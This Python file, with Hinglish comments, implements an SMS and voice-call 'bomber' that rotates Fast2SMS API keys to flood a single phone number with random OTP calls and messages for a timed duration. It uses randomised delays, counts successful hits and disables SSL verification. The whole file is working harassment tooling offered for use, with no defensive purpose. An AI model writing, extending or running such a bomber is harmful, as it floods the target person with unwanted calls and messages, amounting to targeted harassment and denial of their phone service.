# combo_bomber.py
import asyncio
import random
import time
import aiohttp

class ComboBomber:
    def __init__(self, accounts: dict):
        self.accounts = accounts
        self.session = None
        self.jobs = {}
        self._rr = {}

    async def start(self):
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=12),
            connector=aiohttp.TCPConnector(ssl=False),
        )

    async def stop(self):
        if self.session:
            await self.session.close()

    def _next(self, provider):
        pool = self.accounts.get(provider, [])
        if not pool:
            return None
        i = self._rr.get(provider, 0)
        self._rr[provider] = i + 1
        return pool[i % len(pool)]

    async def _fast2sms_voice(self, phone):
        key = self._next("fast2sms")
        if not key: return False
        # Voice API ka format fix kiya
        url = "https://www.fast2sms.com/dev/bulkV2"
        headers = {"authorization": key, "Content-Type": "application/json"}
        payload = {
            "route": "v", 
            "numbers": phone,
            "variables_values": str(random.randint(1000, 9999)) # 4 digit OTP maangta hai voice ke liye
        }
        try:
            async with self.session.post(url, json=payload, headers=headers) as r:
                d = await r.json()
                if d.get("return") is not True:
                    print(f"FAST2SMS VOICE ERROR: {d}")
                return d.get("return") is True
        except Exception as e:
            print(f"VOICE EXCEPTION: {e}")
            return False

    async def _fast2sms_sms(self, phone):
        key = self._next("fast2sms")
        if not key: return False
        # OTP route ki jagah Quick SMS route use kar rahe hain
        url = "https://www.fast2sms.com/dev/bulkV2"
        headers = {"authorization": key, "Content-Type": "application/json"}
        payload = {
            "route": "q", 
            "message": str(random.randint(100000, 999999)),
            "numbers": phone
        }
        try:
            async with self.session.post(url, json=payload, headers=headers) as r:
                d = await r.json()
                if d.get("return") is not True:
                    print(f"FAST2SMS SMS ERROR: {d}")
                return d.get("return") is True
        except Exception as e:
            print(f"SMS EXCEPTION: {e}")
            return False

    async def fire_round(self, phone: str) -> dict:
        results = {"voice_ok": 0, "sms_ok": 0}
        pairs = [
            ("fast2sms", self._fast2sms_voice),
            ("fast2sms", self._fast2sms_sms),
        ]
        random.shuffle(pairs)
        for provider, fn in pairs:
            if provider not in self.accounts or not self.accounts[provider]:
                continue
            ok = await fn(phone)
            if ok:
                if "voice" in fn.__name__: results["voice_ok"] += 1
                else: results["sms_ok"] += 1
            await asyncio.sleep(random.uniform(0.3, 1.2))
        return results

    async def bomb_timed(self, phone: str, duration: int, job_id: str, round_gap: float = 8.0, on_tick=None):
        start_time = time.time()
        end_time = start_time + duration
        self.jobs[job_id] = {"phone": phone, "start": start_time, "end": end_time, "duration": duration, "rounds": 0, "voice_total": 0, "sms_total": 0, "stop": False}

        while time.time() < end_time and not self.jobs[job_id]["stop"]:
            result = await self.fire_round(phone)
            self.jobs[job_id]["rounds"] += 1
            self.jobs[job_id]["voice_total"] += result["voice_ok"]
            self.jobs[job_id]["sms_total"] += result["sms_ok"]

            if on_tick:
                remaining = int(end_time - time.time())
                await on_tick(self.jobs[job_id], remaining, result)

            sleep_until = min(time.time() + round_gap + random.uniform(1.0, 3.0), end_time)
            while time.time() < sleep_until:
                if self.jobs[job_id]["stop"]: break
                await asyncio.sleep(0.5)

        final = self.jobs.pop(job_id)
        return {"rounds": final["rounds"], "voice_calls": final["voice_total"], "sms_otps": final["sms_total"], "duration_actual": int(time.time() - start_time)}

    def stop(self, job_id):
        if job_id in self.jobs:
            self.jobs[job_id]["stop"] = True
            return True
        return False

    def status(self, job_id):
        j = self.jobs.get(job_id)
        if not j: return None
        return {"rounds": j["rounds"], "voice_total": j["voice_total"], "sms_total": j["sms_total"], "remaining": max(0, int(j["end"] - time.time())), "elapsed": int(time.time() - j["start"]), "duration": j["duration"]}
